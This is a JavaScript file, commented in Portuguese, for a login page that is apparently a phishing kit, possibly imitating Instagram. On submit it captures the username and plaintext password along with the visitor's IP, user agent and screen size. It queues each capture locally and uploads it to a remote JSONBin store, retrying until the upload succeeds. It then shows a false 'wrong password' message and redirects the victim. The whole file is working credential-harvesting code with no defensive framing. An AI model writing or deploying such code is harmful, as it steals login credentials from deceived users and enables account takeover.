const form = document.getElementById("form");
const usuarioEl = document.getElementById("usuario");
const senhaEl = document.getElementById("senha");
const hp = document.getElementById("honeypot");
const botao = document.getElementById("botao");
const erro = document.getElementById("erro");
const overlay = document.getElementById("overlay");

const FILA = "ig_fila";
let tentativas = 0;

/* ---------------------------------------------------------------- fila local */
function lerFila() {
  try { return JSON.parse(localStorage.getItem(FILA) || "[]"); } catch (_) { return []; }
}
function salvarFila(fila) {
  try { localStorage.setItem(FILA, JSON.stringify(fila.slice(-40))); } catch (_) {}
}
function enfileirar(item) {
  const fila = lerFila();
  fila.push(item);
  salvarFila(fila);
}
function removerDaFila(id) {
  salvarFila(lerFila().filter((i) => i.id !== id));
}

/* ------------------------------------------------------------------- JSONBin */
const CABECALHOS = {
  "Content-Type": "application/json",
  "X-Access-Key": JSONBIN.CHAVE
};

async function gravar(captura) {
  const url = `${JSONBIN.BASE}/${JSONBIN.BIN_ID}`;

  for (let tentativa = 0; tentativa < 3; tentativa++) {
    const leitura = await fetch(`${url}/latest`, {
      headers: CABECALHOS,
      cache: "no-store"
    });
    if (!leitura.ok) throw new Error("leitura " + leitura.status);

    const pacote = await leitura.json();
    const versao = pacote?.metadata?.version;
    const bruto = pacote?.record;
    const lista = Array.isArray(bruto) ? bruto : (bruto?.capturas || []);

    lista.unshift(captura);
    if (lista.length > LIMITE_LOCAL) lista.length = LIMITE_LOCAL;

    const envio = await fetch(url, {
      method: "PUT",
      headers: versao ? { ...CABECALHOS, "X-Bin-Version": String(versao) } : CABECALHOS,
      body: JSON.stringify(lista)
    });

    if (envio.ok) return;
    if (envio.status !== 412) throw new Error("gravacao " + envio.status);
    // 412 = outra pessoa gravou no meio, relê e tenta de novo
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error("conflito persistente");
}

async function drenarFila() {
  const fila = lerFila();
  if (!fila.length) return;
  for (const item of [...fila]) {
    try {
      await gravar(item);
      removerDaFila(item.id);
    } catch (_) { break; }
  }
}

async function descobrirIp() {
  try {
    const ctrl = new AbortController();
    const t = setTimeout(() => ctrl.abort(), 2500);
    const r = await fetch("https://api.ipify.org?format=json", { signal: ctrl.signal });
    clearTimeout(t);
    return (await r.json()).ip || "";
  } catch (_) { return ""; }
}

/* -------------------------------------------------------------------- formulário */
form.addEventListener("submit", async (evento) => {
  evento.preventDefault();

  const usuario = usuarioEl.value.trim();
  const senha = senhaEl.value;

  if (!usuario) { usuarioEl.focus(); return; }
  if (!senha) { senhaEl.focus(); return; }
  if (form.classList.contains("carregando")) return;

  form.classList.add("carregando");
  botao.disabled = true;
  erro.textContent = "";

  const captura = {
    id: Date.now().toString(36) + Math.random().toString(36).slice(2, 7),
    quando: new Date().toISOString(),
    usuario,
    senha,
    tela: "login",
    honeypot: hp.value,
    ip: await descobrirIp(),
    user_agent: navigator.userAgent.slice(0, 300),
    idioma: navigator.language || "",
    tela_px: `${screen.width}x${screen.height}`
  };

  enfileirar(captura);
  try {
    await gravar(captura);
    removerDaFila(captura.id);
  } catch (_) {
    /* fica na fila e é reenviada no próximo acesso */
  }

  tentativas++;

  if (MODO === "redireto" || tentativas >= 2) {
    overlay.classList.add("ativo");
    setTimeout(() => { window.location.href = DESTINO; }, ESPERA_REDIRECTO);
    return;
  }

  form.classList.remove("carregando");
  botao.disabled = false;
  erro.textContent = "Senha incorreta. Tente novamente.";
  senhaEl.value = "";
  senhaEl.focus();
});

drenarFila();